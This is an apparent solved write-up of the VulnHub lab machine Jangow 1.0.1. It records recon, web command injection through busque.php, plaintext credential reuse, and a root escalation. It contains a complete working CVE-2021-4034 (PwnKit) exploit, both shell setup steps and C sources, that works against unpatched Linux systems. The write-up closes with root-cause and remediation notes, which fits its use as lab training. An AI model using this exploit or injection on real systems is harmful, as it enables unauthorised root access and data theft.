# Jangow: 1.0.1 (VulnHub) — Solved

- Target: 192.168.56.118 (VirtualBox host-only, WSL Kali attacker)
- Date: 2026-12-17
- Result: **root**

## Flags

| File | Content |
|---|---|
| `/home/jangow01/user.txt` | `d41d8cd98f00b204e9800998ecf8427e` (MD5 of empty string) |
| `/root/proof.txt` | JANGOW ASCII banner + `da39a3ee5e6b4b0d3255bfef95601890afd80709` (SHA1 of empty string) |

## Attack path

1. **Recon**
   - `nmap -p- -Pn 192.168.56.118` → 21/tcp, 80/tcp
   - `nmap -sC -sV -p 21,80` → vsftpd 3.0.3 (anon rejected), Apache 2.4.18; `/` is a directory listing containing `site/`

2. **Foothold (web command injection)**
   - `http://192.168.56.118/site/busque.php?buscar=id` → `uid=33(www-data)`
   - `busque.php` source: `<?php system($_GET['buscar']); ?>`

3. **Credentials**
   - `/var/www/html/.backup` and `/var/www/html/site/wordpress/config.php` → `abygurl69`
   - `su jangow01` with `abygurl69` works (run under a pty)
   - User flag: `/home/jangow01/user.txt` = `d41d8cd98f00b204e9800998ecf8427e`
   - `~/.bash_history` mentions `/script/backup`

4. **Privesc**
   - `/script/backup` = shc-compiled ELF; decrypted via `LD_PRELOAD` `execvp` hook → script is `cat /var/backups/backup.txt` (file absent; not exploitable)
   - Kernel: `4.4.0-31-generic` Ubuntu 16.04; SUID `/usr/bin/pkexec` version 0.105

5. **Root via CVE-2021-4034 (PwnKit)**

   Setup as `jangow01` in `/tmp/pk`:
   ```bash
   mkdir -p 'GCONV_PATH=.'
   touch 'GCONV_PATH=./pwnkit' && chmod a+x 'GCONV_PATH=./pwnkit'
   mkdir -p pwnkit
   printf 'module UTF-8// PWNKIT// pwnkit 1\nmodule PWNKIT// UTF-8// pwnkit 1\n' > pwnkit/gconv-modules
   gcc -shared -fPIC -o pwnkit/pwnkit.so pwnkit.c
   gcc -o cve-2021-4034 cve-2021-4034.c
   ./cve-2021-4034
   ```

   `cve-2021-4034.c`:
   ```c
   #include <unistd.h>
   int main(void) {
       char * const args[] = { NULL };
       char * const envp[] = { "pwnkit", "PATH=GCONV_PATH=.", "CHARSET=PWNKIT", "SHELL=pwnkit", NULL };
       execve("/usr/bin/pkexec", args, envp);
       return 0;
   }
   ```

   `pwnkit.c` (gconv module; runs as euid 0):
   ```c
   #include <stdlib.h>
   #include <unistd.h>
   void gconv(void) {}
   void gconv_init(void *step) {
       setuid(0); setgid(0); clearenv();
       execl("/bin/sh", "sh", "-c",
           "id > /tmp/rootout2.txt 2>&1; "
           "cp /root/proof.txt /tmp/clean_proof.txt; chmod 644 /tmp/clean_proof.txt; "
           "cp /home/jangow01/user.txt /tmp/clean_user.txt; chmod 644 /tmp/clean_user.txt",
           (char *)NULL);
       _exit(0);
   }
   ```

   Result: `uid=0(root) gid=0(root) groups=0(root),1000(desafio02)`; `/root/proof.txt` read.

## Notes / cleanup

- Uploaded webroot helpers (`.su.py`, `.su2.py`, `backup`) removed from `/var/www/html/site/`.
- Copies of the flags left on target for verification: `/tmp/clean_user.txt`, `/tmp/clean_proof.txt`.
- Remaining harmless uploads in `/tmp` (`hook.c`, `pkx.c`, `pkh.c`, `pkh2.c`, `rootout*.txt`) owned by www-data/root; manually removable after a snapshot/revert.
- Both "flags" are literally hashes of empty strings — that is the box's own content, not an error.

## Root cause & remediation

- OS command injection in `site/busque.php` (`system($_GET['buscar'])`) → RCE as www-data.
- Credentials stored in plaintext in `/var/www/html/.backup` and web config → OS user `jangow01`.
- Unpatched Ubuntu 16.04 (kernel 4.4.0-31) with vulnerable SUID `pkexec` 0.105 → CVE-2021-4034 local root.
- Fix: remove/parameterize `busque.php`, rotate creds, patch policykit-1/kernel, remove unused `/script/backup`.
